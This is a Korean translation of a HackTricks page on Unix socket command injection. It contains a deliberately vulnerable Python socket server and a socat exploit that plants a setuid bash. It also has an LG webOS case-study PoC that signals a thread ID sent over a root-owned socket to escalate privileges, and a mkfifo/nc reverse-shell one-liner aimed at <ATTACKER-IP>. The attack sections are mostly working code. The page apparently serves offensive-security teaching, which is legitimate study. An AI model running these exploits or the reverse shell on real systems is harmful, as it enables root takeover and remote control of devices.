# <span class="translation-source-anchor" id="socket-command-injection"></span>소켓 명령어 삽입

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="socket-binding-example-with-python"></span>Python을 사용한 소켓 바인딩 예시

다음 예시에서는 **유닉스 소켓을 생성하고** (`/tmp/socket_test.s`), **수신한** 모든 내용을 `os.system`으로 **실행합니다** . 실제로 이런 코드를 발견할 일은 없을 거라고 생각하지만, 이 예시의 목적은 유닉스 소켓을 사용하는 코드가 어떤 모습인지, 최악의 경우 입력을 어떻게 처리해야 하는지 살펴보는 것입니다.

```python:s.py
import socket
import os, os.path
import time
from collections import deque

if os.path.exists("/tmp/socket_test.s"):
  os.remove("/tmp/socket_test.s")

server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
server.bind("/tmp/socket_test.s")
os.system("chmod o+w /tmp/socket_test.s")
while True:
  server.listen(1)
  conn, addr = server.accept()
  datagram = conn.recv(1024)
  if datagram:
    print(datagram)
    os.system(datagram)
    conn.close()
```

Python으로 코드를 **실행**하세요: `python s.py`. 그리고 소켓이 **수신 대기 중인지 확인하세요**:

```python
netstat -a -p --unix | grep "socket_test"
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
unix  2      [ ACC ]     STREAM     LISTENING     901181   132748/python        /tmp/socket_test.s
```

**익스플로잇**

```python
echo "cp /bin/bash /tmp/bash; chmod +s /tmp/bash; chmod +x /tmp/bash;" | socat - UNIX-CLIENT:/tmp/socket_test.s
```

## <span class="translation-source-anchor" id="case-study-root-owned-unix-socket-signal-triggered-escalation-lg-webos"></span>사례 연구: 루트 소유 UNIX 소켓의 신호 트리거 권한 상승(LG webOS)

일부 권한이 높은 데몬은 신뢰할 수 없는 입력을 받는 루트 소유 UNIX 소켓을 노출하고, 권한이 필요한 작업을 스레드 ID 및 신호와 연결합니다. 프로토콜을 통해 권한이 없는 클라이언트가 대상 네이티브 스레드를 지정할 수 있다면, 권한이 필요한 코드 경로를 트리거해 권한을 상승시킬 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

주요 분석 글과 취약점 공개 자료에는 다음과 같은 순서가 설명되어 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

관찰된 패턴:
- 루트 소유 소켓(예: /tmp/remotelogger)에 연결합니다.
- 스레드를 생성하고 해당 네이티브 스레드 ID(TID)를 가져옵니다.
- 패딩과 함께 TID를 패킹해 요청으로 전송하고 확인 응답을 받습니다.
- 해당 TID에 특정 신호를 보내 권한이 필요한 동작을 트리거합니다.

아래의 간략한 PoC는 이 순서를 그대로 보여줍니다.<sup>[[1]](#references)[[2]](#references)</sup>
최소 PoC 개요:

```python
import socket, struct, os, threading, time
# Spawn a thread so we have a TID we can signal
th = threading.Thread(target=time.sleep, args=(600,)); th.start()
tid = th.native_id  # Python >=3.8
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/tmp/remotelogger")
s.sendall(struct.pack('<L', tid) + b'A'*0x80)
s.recv(4)  # sync
os.kill(tid, 4)  # deliver SIGILL (example from the case)
```

이를 루트 셸로 연결하려면 간단한 명명된 파이프 + nc 패턴을 사용할 수 있습니다.<sup>[[2]](#references)</sup>

```bash
rm -f /tmp/f; mkfifo /tmp/f
cat /tmp/f | /bin/sh -i 2>&1 | nc <ATTACKER-IP> 23231 > /tmp/f
```

Notes:
- 이러한 유형의 버그는 권한이 없는 클라이언트 상태(TID)에서 파생된 값을 신뢰하고 이를 권한이 필요한 신호 핸들러나 로직에 연결할 때 발생합니다.<sup>[[1]](#references)</sup>
- 소켓에서 자격 증명을 확인하고, 메시지 형식을 검증하며, 권한이 필요한 작업을 외부에서 제공된 스레드 식별자와 분리해 보안을 강화하세요.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [재미 삼아 하는 webOS 탈옥(그냥 재미로)](https://ut.buglloc.com/2025/01/webos-jailbreak/)
- [2] [LG WebOS TV 경로 탐색, 인증 우회 및 기기 완전 장악(SSD 공개 자료)](https://ssd-disclosure.com/lg-webos-tv-path-traversal-authentication-bypass-and-full-device-takeover/)

{{#include ../../banners/hacktricks-training.md}}
